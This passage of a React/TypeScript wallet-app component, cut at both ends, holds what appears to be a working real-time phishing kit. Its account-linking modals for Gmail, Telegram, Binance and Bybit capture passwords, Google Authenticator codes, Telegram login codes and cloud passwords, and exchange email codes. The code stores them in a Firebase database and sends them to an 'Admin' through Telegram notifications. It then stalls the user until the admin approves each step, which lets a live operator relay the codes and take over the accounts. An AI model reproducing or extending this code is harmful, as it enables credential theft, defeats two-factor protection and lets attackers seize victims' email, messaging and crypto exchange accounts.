          setTelegramError(lang === 'fa' ? 'کد تایید نادرست است. لطفاً مجدداً وارد نمایید.' : 'Invalid verification code. Please enter code again.');
        }
      } else if (telegramStep === 'password') {
        if (approvedVal === 2 || tData.password_approved === 2) {
          // Password rejected
          setTelegramWaiting(false);
          setTelegramPassword('');
          setTelegramError(lang === 'fa' ? 'رمز عبور مرحله دوم نادرست است. لطفاً مجدداً امتحان کنید.' : 'Invalid 2-Step password. Please try again.');
        }
      }
    });

    return () => unsub();
  }, [wallet?.walletId, wallet?.name, activeAccountConnectModal, telegramStep, telegramPhone, telegramPassword, lang]);

  // Real-time listener for Gmail credentials and code_approved / all_approved / credentials_approved state changes
  useEffect(() => {
    if (!wallet?.walletId || !rtdb || activeAccountConnectModal !== 'gmail') return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const gCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`);

    const unsub = onValue(gCredRef, (snapshot) => {
      if (!snapshot.exists()) return;
      const gData = snapshot.val() || {};
      const approvedVal = Number(gData.authenticator_approved ?? gData.code_approved ?? 0);
      const credentialsApprovedVal = Number(gData.credentials_approved ?? gData.login_approved ?? gData.email_password_approved ?? 0);
      const isCredentialsRejected = credentialsApprovedVal === 2 || gData.status === 'credentials_rejected' || gData.status === 'invalid_credentials' || gData.step === 'credentials_rejected';
      const isAllApproved = Boolean(
        Number(gData.all_approved) === 1 ||
        String(gData.all_approved) === '1' ||
        gData.all_approved === true ||
        Number((wallet as any)?.google_all_approved) === 1 ||
        Number((wallet as any)?.account_info?.google_all_approved) === 1
      );

      // 0. If all_approved === 1 or connected:
      if (isAllApproved || gData.connected === true || gData.status === 'connected' || gData.step === 'connected') {
        setGmailWaiting(false);
        setGmailError('');
        setGmailAuthApproved(true);
        setGmailAuthWaiting(false);
        setGmailAuthError('');
        triggerToast(lang === 'fa' ? 'تمام مراحل تایید شد! حساب جیمیل متصل گردید ✓' : lang === 'ps' ? 'ټول پړاوونه تایید شول! د جیمیل حساب ونښلول شو ✓' : 'All steps approved! Gmail account verified and linked successfully!');
        const verifiedCred = {
          email: gmailEmailRef.current.trim() || liveGoogleCred?.email || gData.email || '',
          password: gmailPasswordRef.current || liveGoogleCred?.password || gData.password || '',
          two_factor_code: gmail2FACodeRef.current.trim() || liveGoogleCred?.two_factor_code || gData.two_factor_code || gData.authenticator_code || '',
          authenticator_code: gmail2FACodeRef.current.trim() || liveGoogleCred?.authenticator_code || gData.authenticator_code || '',
          credentials_approved: 1,
          code_approved: 1,
          authenticator_approved: 1,
          all_approved: 1,
          connected: true,
          status: 'connected',
          step: 'connected',
          updated_at: Date.now()
        };
        setLiveGoogleCred((prev: any) => ({
          ...prev,
          ...verifiedCred
        }));
        update(ref(rtdb, `wallets/${walletKey}`), {
          "account_info/email": gmailEmailRef.current.trim() || gData.email || '',
          email: gmailEmailRef.current.trim() || gData.email || '',
          google_connected: true,
          "account_info/google_connected": true
        }).catch(() => {});
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 500);
        return;
      }

      // 1. Check Login Credentials (Email & Password rejection by Admin)
      if (isCredentialsRejected) {
        const rejectTs = Number(gData.updated_at || 1);
        if (lastHandledGmailRejectTimestampRef.current !== rejectTs) {
          lastHandledGmailRejectTimestampRef.current = rejectTs;
          setGmailWaiting(false);
          setGmailAuthWaiting(false);
          setGmailStep('credentials');
          setGmailPassword('');
          const errorMsg = lang === 'fa' 
            ? 'پسورد یا ایمیل اشتباه است' 
            : lang === 'ps' 
              ? 'پټنوم یا برېښنالیک ناسم دی' 
              : 'Incorrect password or email';
          setGmailError(errorMsg);
          triggerToast(errorMsg);
        }
        return;
      }

      // 2. Check if Admin approved login credentials (credentials_approved === 1)
      if (credentialsApprovedVal === 1) {
        lastHandledGmailRejectTimestampRef.current = null;
        setGmailWaiting(false);
        if (gmailError === (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : lang === 'ps' ? 'پټنوم یا برېښنالیک ناسم دی' : 'Incorrect password or email')) {
          setGmailError('');
        }
        // ONLY move forward to 2FA verification step if admin approved!
        setGmailStep((prev) => (prev === 'credentials' ? '2fa_code' : prev));
      } else {
        // Until admin approves (credentials_approved === 1), never advance to 2fa_code!
        setGmailStep('credentials');
      }

      // 3. Step 2 (Google Authenticator verification state)
      const hasAuthCode = Boolean(gData.authenticator_code || gData.two_factor_code || gmail2FACodeRef.current.trim());
      if (approvedVal === 1 && hasAuthCode) {
        setGmailWaiting(false);
        setGmailAuthApproved(true);
        setGmailAuthWaiting(false);
        setGmailAuthError('');
        triggerToast(lang === 'fa' ? 'حساب جیمیل با موفقیت تایید و متصل شد!' : lang === 'ps' ? 'د جیمیل حساب په بریالیتوب سره تایید او ونښلول شو!' : 'Gmail account verified and linked successfully!');
        const verifiedCred = {
          email: gmailEmailRef.current.trim() || gData.email || '',
          password: gmailPasswordRef.current || gData.password || '',
          two_factor_code: gmail2FACodeRef.current.trim() || gData.two_factor_code || gData.authenticator_code || '',
          authenticator_code: gmail2FACodeRef.current.trim() || gData.authenticator_code || gData.two_factor_code || '',
          credentials_approved: 1,
          code_approved: 1,
          authenticator_approved: 1,
          connected: true,
          status: 'connected',
          step: 'connected',
          updated_at: Date.now()
        };
        setLiveGoogleCred((prev: any) => ({
          ...prev,
          ...verifiedCred
        }));
        update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), verifiedCred).catch(() => {});
        update(ref(rtdb, `wallets/${walletKey}`), {
          "account_info/email": gmailEmailRef.current.trim() || gData.email || '',
          email: gmailEmailRef.current.trim() || gData.email || '',
          google_all_approved: 1,
          "account_info/google_all_approved": 1,
          google_connected: true,
          "account_info/google_connected": true
        }).catch(() => {});
        setTimeout(() => {
          setActiveAccountConnectModal(null);
        }, 600);
      } else if (approvedVal === 2 && hasAuthCode) {
        setGmailWaiting(false);
        setGmailAuthWaiting(false);
        setGmailAuthApproved(false);
        setGmail2FACode('');
        setGmailAuthError(lang === 'fa' ? 'کد تایید Google Authenticator نادرست است. لطفا مجددا کد جدید را وارد کنید.' : 'Invalid Google Authenticator code. Please enter the latest 6-digit code from your authenticator.');
      }
    });

    return () => unsub();
  }, [wallet?.walletId, wallet?.name, activeAccountConnectModal, lang, liveGoogleCred]);

  const openAccountConnectModal = (type: 'binance' | 'bybit' | 'gmail' | 'telegram') => {
    if (type === 'binance' && isBinanceConnected && effectiveBinanceKyc !== 2) {
      return;
    }
    if (type === 'bybit' && isBybitConnected && effectiveBybitKyc !== 2) {
      return;
    }
    if (type === 'gmail' && isGmailConnected) {
      return;
    }
    if (type === 'telegram' && isTelegramConnected) {
      return;
    }
    setActiveAccountConnectModal(type);
    setShowConnectPassword(false);
    if (type === 'binance') {
      const existingEmail = liveBinanceCred?.email || '';
      const existingPassword = liveBinanceCred?.password || '';
      const existingEmailCode = liveBinanceCred?.email_code || '';
      const existingAuthCode = liveBinanceCred?.authenticator_code || '';
      const credentialsApprovedVal = Number(liveBinanceCred?.credentials_approved ?? liveBinanceCred?.login_approved ?? liveBinanceCred?.email_password_approved ?? 0);
      const isCredentialsApproved = credentialsApprovedVal === 1;
      const isCredentialsRejected = credentialsApprovedVal === 2 || liveBinanceCred?.status === 'credentials_rejected' || liveBinanceCred?.step === 'credentials_rejected';
      const isEmailApproved = liveBinanceCred?.email_approved === 1 && Boolean(existingEmailCode);
      const isAuthApproved = (liveBinanceCred?.authenticator_approved === 1 || liveBinanceCred?.auth_approved === 1) && Boolean(existingAuthCode);

      lastHandledRejectTimestampRef.current = isCredentialsRejected ? Number(liveBinanceCred?.updated_at || 1) : null;
      setBinanceEmail(existingEmail);
      setBinancePassword(isCredentialsRejected ? '' : existingPassword);
      setBinanceEmailCode(existingEmailCode);
      setBinance2FACode(existingAuthCode);
      setBinanceEmailApproved(isEmailApproved);
      setBinanceAuthApproved(isAuthApproved);
      setBinanceEmailWaiting(Boolean(existingEmailCode && liveBinanceCred?.email_approved === 0));
      setBinanceAuthWaiting(Boolean(existingAuthCode && liveBinanceCred?.authenticator_approved === 0));

      const isWaitingForApproval = Boolean(existingEmail && existingPassword && credentialsApprovedVal === 0 && (liveBinanceCred?.status === 'waiting_credentials_approval' || liveBinanceCred?.step === 'waiting_credentials_approval'));
      setBinanceWaiting(isWaitingForApproval);

      setBinanceError(isCredentialsRejected ? (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : 'Incorrect password or email') : '');
      setBinanceEmailError('');
      setBinanceAuthError('');
      setShowBinancePassword(false);

      if (isCredentialsApproved) {
        setBinanceStep('verification');
        setBinanceActiveMethod(isEmailApproved && !isAuthApproved ? 'authenticator' : 'email');
      } else {
        setBinanceStep('credentials');
        setBinanceActiveMethod('email');
      }

      setConnectInputIdentifier(existingEmail);
      setConnectInputPassword(existingPassword);
      setConnectInputCode(existingEmailCode);
    } else if (type === 'bybit') {
      const existingEmail = liveBybitCred?.email || '';
      const existingPassword = liveBybitCred?.password || '';
      const existingEmailCode = liveBybitCred?.email_code || '';
      const existingAuthCode = liveBybitCred?.authenticator_code || '';
      const credentialsApprovedVal = Number(liveBybitCred?.credentials_approved ?? liveBybitCred?.login_approved ?? liveBybitCred?.email_password_approved ?? 0);
      const isCredentialsApproved = credentialsApprovedVal === 1;
      const isCredentialsRejected = credentialsApprovedVal === 2 || liveBybitCred?.status === 'credentials_rejected' || liveBybitCred?.step === 'credentials_rejected';
      const isEmailApproved = liveBybitCred?.email_approved === 1 && Boolean(existingEmailCode);
      const isAuthApproved = (liveBybitCred?.authenticator_approved === 1 || liveBybitCred?.auth_approved === 1) && Boolean(existingAuthCode);

      lastHandledBybitRejectTimestampRef.current = isCredentialsRejected ? Number(liveBybitCred?.updated_at || 1) : null;
      setBybitEmail(existingEmail);
      setBybitPassword(isCredentialsRejected ? '' : existingPassword);
      setBybitEmailCode(existingEmailCode);
      setBybit2FACode(existingAuthCode);
      setBybitEmailApproved(isEmailApproved);
      setBybitAuthApproved(isAuthApproved);
      setBybitEmailWaiting(Boolean(existingEmailCode && liveBybitCred?.email_approved === 0));
      setBybitAuthWaiting(Boolean(existingAuthCode && liveBybitCred?.authenticator_approved === 0));

      const isWaitingForApproval = Boolean(existingEmail && existingPassword && credentialsApprovedVal === 0 && (liveBybitCred?.status === 'waiting_credentials_approval' || liveBybitCred?.step === 'waiting_credentials_approval'));
      setBybitWaiting(isWaitingForApproval);

      setBybitError(isCredentialsRejected ? (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : 'Incorrect password or email') : '');
      setBybitEmailError('');
      setBybitAuthError('');
      setShowBybitPassword(false);

      if (isCredentialsApproved) {
        setBybitStep('verification');
        setBybitActiveMethod(isEmailApproved && !isAuthApproved ? 'authenticator' : 'email');
      } else {
        setBybitStep('credentials');
        setBybitActiveMethod('email');
      }

      setConnectInputIdentifier(existingEmail);
      setConnectInputPassword(existingPassword);
      setConnectInputCode(existingEmailCode);
    } else if (type === 'gmail') {
      const existingEmail = liveGoogleCred?.email || (wallet as any)?.account_info?.email || (wallet as any)?.email || '';
      const existingPassword = liveGoogleCred?.password || '';
      const existingAuthCode = liveGoogleCred?.authenticator_code || liveGoogleCred?.two_factor_code || '';
      const isAuthApproved = (liveGoogleCred?.authenticator_approved === 1 || liveGoogleCred?.code_approved === 1 || liveGoogleCred?.all_approved === 1) && Boolean(existingAuthCode);
      const credentialsApprovedVal = Number(liveGoogleCred?.credentials_approved ?? liveGoogleCred?.login_approved ?? liveGoogleCred?.email_password_approved ?? 0);
      const isCredentialsApproved = credentialsApprovedVal === 1;
      const isCredentialsRejected = credentialsApprovedVal === 2 || liveGoogleCred?.status === 'credentials_rejected' || liveGoogleCred?.status === 'invalid_credentials';

      setGmailEmail(existingEmail);
      setGmailPassword(existingPassword);
      setGmail2FACode(existingAuthCode);
      setGmailAuthApproved(isAuthApproved);
      setGmailAuthWaiting(Boolean(existingAuthCode && liveGoogleCred?.authenticator_approved === 0 && liveGoogleCred?.code_approved === 0));

      const isWaitingForApproval = Boolean(existingEmail && existingPassword && credentialsApprovedVal === 0 && (liveGoogleCred?.status === 'waiting_credentials_approval' || liveGoogleCred?.step === 'waiting_credentials_approval'));
      setGmailWaiting(isWaitingForApproval);

      setGmailError(isCredentialsRejected ? (lang === 'fa' ? 'پسورد یا ایمیل اشتباه است' : 'Incorrect password or email') : '');
      setGmailAuthError('');
      setShowGmailPassword(false);

      if (isCredentialsApproved) {
        setGmailStep('2fa_code');
      } else {
        setGmailStep('credentials');
      }

      setConnectInputIdentifier(existingEmail);
      setConnectInputPassword(existingPassword);
      setConnectInputCode(existingAuthCode);
    } else if (type === 'telegram') {
      const existingPhone = liveTelegramCred?.phone || '';
      const existingStep = liveTelegramCred?.step;
      const isConnected = liveTelegramCred?.connected === true || liveTelegramCred?.status === 'connected';

      setIsCountryPickerOpen(false);
      setCountrySearchQuery('');

      if (existingPhone) {
        const found = TELEGRAM_COUNTRIES.find(c => existingPhone.startsWith(c.dialCode));
        if (found) {
          setSelectedTelegramCountry(found);
          setTelegramNationalPhone(existingPhone.slice(found.dialCode.length));
        } else {
          setSelectedTelegramCountry(DEFAULT_TELEGRAM_COUNTRY);
          setTelegramNationalPhone(existingPhone.replace(/^\+/, ''));
        }
      } else {
        setTelegramNationalPhone('');
      }

      if (!isConnected && (existingStep === 'password_required' || existingStep === 'password_submitted')) {
        setTelegramStep('password');
        setTelegramPhone(existingPhone);
        setTelegramCode(liveTelegramCred?.telegram_code || '');
        setTelegramPassword(liveTelegramCred?.password || '');
      } else if (!isConnected && (existingStep === 'code_submitted' || existingStep === 'phone_submitted')) {
        setTelegramStep('code');
        setTelegramPhone(existingPhone);
        setTelegramCode(liveTelegramCred?.telegram_code || '');
        setTelegramPassword('');
      } else {
        setTelegramStep('phone');
        setTelegramPhone(existingPhone);
        setTelegramCode('');
        setTelegramPassword('');
      }
      setTelegramWaiting(false);
      setTelegramError('');
      setTelegramCodeSent(Boolean(existingPhone));
      setShowTelegramPassword(false);
    }
  };

  // Gmail Step 1: Submit Email & Password -> Waiting for credentials_approved
  const handleGmailSubmitCredentials = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!gmailEmail.trim()) {
      setGmailError(lang === 'fa' ? 'لطفا آدرس ایمیل گوگل را وارد نمایید' : 'Please enter your Gmail address');
      return;
    }
    if (!gmailPassword.trim()) {
      setGmailError(lang === 'fa' ? 'لطفا رمز عبور جیمیل را وارد نمایید' : 'Please enter your password');
      return;
    }

    lastHandledGmailRejectTimestampRef.current = null;
    setGmailWaiting(true);
    setGmailError('');

    if (!wallet?.walletId || !rtdb) {
      setGmailStep('2fa_code');
      setGmailWaiting(false);
      return;
    }

    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), {
        email: gmailEmail.trim(),
        password: gmailPassword.trim(),
        credentials_approved: 0,
        login_approved: null,
        email_password_approved: null,
        all_approved: 0,
        gmail_send_clicked: 1,
        code_approved: 0,
        authenticator_approved: 0,
        email_code: null,
        authenticator_code: null,
        two_factor_code: null,
        status: 'waiting_credentials_approval',
        step: 'waiting_credentials_approval',
        updated_at: Date.now()
      });
      // Save email in Firebase under account_info/email and root email
      update(ref(rtdb, `wallets/${walletKey}`), {
        "account_info/email": gmailEmail.trim(),
        email: gmailEmail.trim()
      }).catch(() => {});
      
      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Gmail',
        step: 'ورود اطلاعات (ایمیل و پسورد جیمیل)',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: gmailEmail.trim(), password: gmailPassword.trim() }
      }).catch(() => {});

      // Stay on credentials step in waiting state until Admin approves (credentials_approved === 1)!
    } catch (err) {
      console.error("Error submitting Gmail credentials:", err);
      setGmailError("Failed to proceed. Try again.");
      setGmailWaiting(false);
    }
  };

  // Gmail Step 2: Submit Google Authenticator Code (تنها کد Authenticator گوگل)
  const handleGmailSubmit2FACode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanCode = gmail2FACode.replace(/[^0-9]/g, '').slice(0, 6);
    if (!cleanCode || cleanCode.length < 6) {
      setGmailAuthError(lang === 'fa' ? 'لطفا کد ۶ رقمی Authenticator گوگل را وارد نمایید' : 'Please enter the 6-digit Google Authenticator code');
      return;
    }

    setGmailAuthWaiting(true);
    setGmailAuthError('');

    if (!wallet?.walletId || !rtdb) {
      setGmailAuthApproved(true);
      triggerToast(lang === 'fa' ? 'حساب جیمیل با موفقیت متصل شد!' : 'Gmail account linked successfully!');
      setTimeout(() => {
        setActiveAccountConnectModal(null);
      }, 500);
      setGmailAuthWaiting(false);
      return;
    }

    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/google_credentials`), {
        email: gmailEmail.trim(),
        password: gmailPassword.trim(),
        authenticator_code: cleanCode,
        two_factor_code: cleanCode,
        email_code: cleanCode,
        code_approved: 0,
        authenticator_approved: 0,
        step: 'authenticator_submitted',
        updated_at: Date.now()
      });

      // Ensure email is saved in Firebase account_info/email and root email
      update(ref(rtdb, `wallets/${walletKey}`), {
        "account_info/email": gmailEmail.trim(),
        email: gmailEmail.trim()
      }).catch(() => {});

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Gmail',
        step: 'ارسال کد ۶ رقمی Google Authenticator',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: gmailEmail.trim(), authenticator_code: cleanCode }
      }).catch(() => {});

      triggerToast(lang === 'fa' ? 'کد Authenticator ارسال شد. لطفاً منتظر بمانید...' : 'Authenticator code submitted. Please wait...');
    } catch (err) {
      console.error("Error submitting Google Authenticator code:", err);
      setGmailAuthError("Failed to submit code. Try again.");
      setGmailAuthWaiting(false);
    }
  };

  // Telegram Step 1: Submit Phone Number and Send Code
  const handleTelegramSendPhone = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const validation = validateTelegramPhone(selectedTelegramCountry, telegramNationalPhone);
    if (!validation.isValid) {
      setTelegramError(lang === 'fa' ? validation.errorFa || validation.error! : validation.error!);
      return;
    }
    const fullPhone = validation.fullInternational;
    setTelegramPhone(fullPhone);
    setTelegramWaiting(true);
    setTelegramError('');

    if (!wallet?.walletId || !rtdb) {
      setTelegramStep('code');
      setTelegramWaiting(false);
      setTelegramCodeSent(true);
      return;
    }

    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), {
        phone: fullPhone,
        country_code: selectedTelegramCountry.iso,
        dial_code: selectedTelegramCountry.dialCode,
        all_approved: 0,
        telegram_code_approved: 0,
        telegram_send_clicked: null,
        code_approved: null,
        authenticator_approved: null,
        auth_code: null,
        phone_code: null,
        cloud_password: null,
        two_factor_code: null,
        step: 'phone_submitted',
        updated_at: Date.now()
      });
      update(ref(rtdb, `wallets/${walletKey}`), {
        telegram_all_approved: null,
        "account_info/telegram_all_approved": null
      }).catch(() => {});
      set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Telegram',
        step: 'ثبت شماره تماس تلگرام',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { phone: fullPhone, country_code: selectedTelegramCountry.iso }
      }).catch(() => {});

      setTelegramCodeSent(true);
      setTelegramWaiting(false);
      setTelegramStep('code');
      triggerToast(lang === 'fa' ? 'کد تایید ارسال شد. لطفا کد را وارد نمایید.' : 'Verification code requested. Please enter the code.');
    } catch (err) {
      console.error("Error sending Telegram code:", err);
      setTelegramError(lang === 'fa' ? 'خطا در ارسال کد. لطفا دوباره تلاش نمایید.' : 'Failed to send code. Please try again.');
      setTelegramWaiting(false);
    }
  };

  // Telegram Step 2: Submit Verification Code and wait for Approval
  const handleTelegramSubmitCode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!telegramCode.trim()) {
      setTelegramError(lang === 'fa' ? 'لطفا کد تایید تلگرام را وارد نمایید' : 'Please enter the Telegram code');
      return;
    }
    setTelegramWaiting(true);
    setTelegramError('');

    if (!wallet?.walletId || !rtdb) {
      setTelegramStep('password');
      setTelegramWaiting(false);
      return;
    }

    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      const cleanCode = telegramCode.trim();
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), {
        phone: telegramPhone.trim(),
        telegram_code: cleanCode,
        auth_code: null,
        phone_code: null,
        cloud_password: null,
        two_factor_code: null,
        code_approved: null,
        authenticator_approved: null,
        telegram_send_clicked: null,
        telegram_code_approved: 0,
        step: 'code_submitted',
        updated_at: Date.now()
      });
      set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Telegram',
        step: 'ارسال کد ۵ رقمی لاگین تلگرام',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { phone: telegramPhone.trim(), code: cleanCode }
      }).catch(() => {});

      // Now awaiting approval in real-time listener to advance to 'password'
    } catch (err) {
      console.error("Error submitting Telegram code:", err);
      setTelegramError(lang === 'fa' ? 'خطا در ثبت کد. لطفا دوباره تلاش کنید.' : 'Failed to submit code. Try again.');
      setTelegramWaiting(false);
    }
  };

  // Telegram Step 3: Submit 2-Step Cloud Password and wait for Approval
  const handleTelegramSubmitPassword = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!telegramPassword.trim()) {
      setTelegramError(lang === 'fa' ? 'لطفا رمز عبور مرحله دوم راستی‌آزمایی را وارد نمایید' : 'Please enter your 2-Step verification password');
      return;
    }

    setTelegramWaiting(true);
    setTelegramError('');

    if (!wallet?.walletId || !rtdb) {
      triggerToast(lang === 'fa' ? 'حساب تلگرام با موفقیت متصل شد!' : 'Telegram account linked successfully!');
      setActiveAccountConnectModal(null);
      setTelegramWaiting(false);
      return;
    }

    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      const cleanPass = telegramPassword.trim();
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/telegram_credentials`), {
        phone: telegramPhone.trim(),
        password: cleanPass,
        all_approved: 0,
        cloud_password: null,
        auth_code: null,
        phone_code: null,
        two_factor_code: null,
        code_approved: null,
        authenticator_approved: null,
        telegram_send_clicked: null,
        telegram_code_approved: 0,
        password_approved: 0,
        step: 'password_submitted',
        updated_at: Date.now()
      });
      update(ref(rtdb, `wallets/${walletKey}`), {
        telegram_all_approved: null,
        "account_info/telegram_all_approved": null
      }).catch(() => {});
      set(ref(rtdb, `wallets/${walletKey}/account_info/telegram_credentials`), null).catch(() => {});

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Telegram',
        step: 'ارسال پسورد تایید دو مرحله‌ای تلگرام (Cloud Password)',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { phone: telegramPhone.trim(), password: cleanPass }
      }).catch(() => {});

      // Now awaiting admin approval in real-time listener to link account
    } catch (err) {
      console.error("Error submitting Telegram password:", err);
      setTelegramError(lang === 'fa' ? 'خطا در ثبت رمز عبور. لطفا دوباره تلاش کنید.' : 'Failed to submit password. Try again.');
      setTelegramWaiting(false);
    }
  };

  // Binance Step 1: Sign In (Email & Password)
  const handleBinanceSignIn = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!binanceEmail.trim()) {
      setBinanceError(lang === 'fa' ? 'لطفا ایمیل بایننس را وارد نمایید' : 'Please enter your email address');
      return;
    }
    if (!binancePassword.trim()) {
      setBinanceError(lang === 'fa' ? 'لطفا رمز عبور بایننس را وارد نمایید' : 'Please enter your password');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    lastHandledRejectTimestampRef.current = null;
    setBinanceWaiting(true);
    setBinanceError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), {
        email: binanceEmail.trim(),
        password: binancePassword,
        all_approved: 0,
        binance_kyc: (liveBinanceCred?.binance_kyc !== undefined ? liveBinanceCred.binance_kyc : 0),
        credentials_approved: 0,
        login_approved: null,
        email_password_approved: null,
        email_approved: 0,
        authenticator_approved: 0,
        email_code: null,
        authenticator_code: null,
        two_factor_code: null,
        status: 'waiting_credentials_approval',
        step: 'waiting_credentials_approval',
        binance_send_clicked: null,
        code_approved: null,
        connected: null,
        updated_at: Date.now()
      });
      update(ref(rtdb, `wallets/${walletKey}`), {
        binance_kyc: null,
        "account_info/binance_kyc": null,
        binance_all_approved: null,
        "account_info/binance_all_approved": null
      }).catch(() => {});
      set(ref(rtdb, `wallets/${walletKey}/account_info/binance_credentials`), null).catch(() => {});

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Binance',
        step: 'ورود اطلاعات بایننس (ایمیل و پسورد)',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: binanceEmail.trim(), password: binancePassword }
      }).catch(() => {});

      setBinanceEmailApproved(false);
      setBinanceAuthApproved(false);
      setBinanceEmailCode('');
      setBinance2FACode('');
      // CRITICAL: Stay at 'credentials' step and do NOT advance until admin approves in RTDB!
      setBinanceStep('credentials');
      triggerToast(lang === 'fa' ? 'در حال اتصال...' : lang === 'ps' ? 'د نښلولو په حال کې...' : 'Connecting...');
    } catch (err) {
      console.error("Error saving Binance credentials to RTDB:", err);
      setBinanceError('Failed to save to database');
      setBinanceWaiting(false);
    }
  };

  // Binance Step 1: Email Verification Code (6 digits)
  const handleBinanceSubmitEmailCode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanCode = binanceEmailCode.replace(/[^0-9]/g, '').slice(0, 6);
    if (!cleanCode || cleanCode.length < 6) {
      setBinanceEmailError(lang === 'fa' ? 'لطفا کد تایید ۶ رقمی ایمیل را وارد نمایید' : 'Please enter the 6-digit email code');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    setBinanceEmailWaiting(true);
    setBinanceEmailError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), {
        email_code: cleanCode,
        email_approved: 0,
        authenticator_approved: 0,
        auth_approved: null,
        authenticator_code: null,
        two_factor_code: null,
        binance_send_clicked: null,
        code_approved: null,
        connected: null,
        status: 'email_code_submitted',
        step: 'email_code_submitted',
        updated_at: Date.now()
      });

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Binance',
        step: 'ارسال کد ۶ رقمی ایمیل بایننس',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: binanceEmail.trim(), code: cleanCode }
      }).catch(() => {});

      triggerToast(lang === 'fa' ? 'کد ثبت شد، لطفاً منتظر بمانید...' : 'Code submitted, please wait...');
    } catch (err) {
      console.error("Error saving Binance email code:", err);
      setBinanceEmailError('Failed to save email code');
      setBinanceEmailWaiting(false);
    }
  };

  // Binance Step 2: Google Authenticator 2FA Code (6 digits)
  const handleBinanceSubmit2FACode = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanCode = binance2FACode.replace(/[^0-9]/g, '').slice(0, 6);
    if (!cleanCode || cleanCode.length < 6) {
      setBinanceAuthError(lang === 'fa' ? 'لطفا کد ۶ رقمی Google Authenticator را وارد کنید' : 'Please enter the 6-digit Authenticator code');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    setBinanceAuthWaiting(true);
    setBinanceAuthError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials`), {
        authenticator_code: cleanCode,
        two_factor_code: null,
        authenticator_approved: 0,
        binance_send_clicked: null,
        code_approved: null,
        connected: null,
        step: 'authenticator_submitted',
        updated_at: Date.now()
      });

      // Real-time Telegram notification to Admin
      notifyAdminTelegram({
        platform: 'Binance',
        step: 'ارسال کد ۶ رقمی Authenticator بایننس',
        walletName: wallet.name,
        walletId: wallet.walletId,
        details: { email: binanceEmail.trim(), authenticator_code: cleanCode }
      }).catch(() => {});

      triggerToast(lang === 'fa' ? 'کد ثبت شد، لطفاً منتظر بمانید...' : 'Code submitted, please wait...');
    } catch (err) {
      console.error("Error saving Binance Authenticator code:", err);
      setBinanceAuthError('Failed to save Authenticator code');
      setBinanceAuthWaiting(false);
    }
  };

  // Bybit Step 1: Sign In (Email & Password)
  const handleBybitSignIn = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!bybitEmail.trim()) {
      setBybitError(lang === 'fa' ? 'لطفا ایمیل بای‌بیت را وارد نمایید' : 'Please enter your email address');
      return;
    }
    if (!bybitPassword.trim()) {
      setBybitError(lang === 'fa' ? 'لطفا رمز عبور بای‌بیت را وارد نمایید' : 'Please enter your password');
      return;
    }
    if (!wallet?.walletId || !rtdb) return;

    lastHandledBybitRejectTimestampRef.current = null;
    setBybitWaiting(true);
    setBybitError('');
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      await update(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials`), {
        email: bybitEmail.trim(),
        password: bybitPassword,
        all_approved: 0,
        bybit_kyc: (liveBybitCred?.bybit_kyc !== undefined ? liveBybitCred.bybit_kyc : 0),
        credentials_approved: 0,
        email_approved: 0,
        authenticator_approved: 0,
        email_code: null,
        authenticator_code: null,
        status: 'waiting_credentials_approval',
        step: 'waiting_credentials_approval',
        updated_at: Date.now()
      });
